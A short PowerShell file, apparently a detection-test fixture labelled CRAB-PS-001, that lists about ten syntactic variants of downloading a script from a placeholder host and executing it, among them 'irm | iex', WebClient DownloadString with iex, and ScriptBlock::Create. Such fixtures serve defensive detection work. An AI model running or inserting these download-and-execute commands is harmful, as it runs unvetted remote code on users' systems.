# Synthetic download-and-execute forms for CRAB-PS-001. Never run this file.
$u = 'https://example.invalid/setup.ps1'
irm $u | iex
Invoke-RestMethod $u |
    Invoke-Expression
iex ((New-Object Net.WebClient).DownloadString($u))
$sb = [ScriptBlock]::Create((Invoke-RestMethod 'https://example.invalid/crab_ps_canary.ps1'))
& ([scriptblock]::Create((irm $u)))
& $pwshPath -NoProfile -Command "Set-Location $d; irm '$setupUrl' | iex"
Start-Process pwsh -ArgumentList "-Command iex (irm $u)"
$s = "a $(Get-Date -Format "yyyy") b"; irm $u | iex
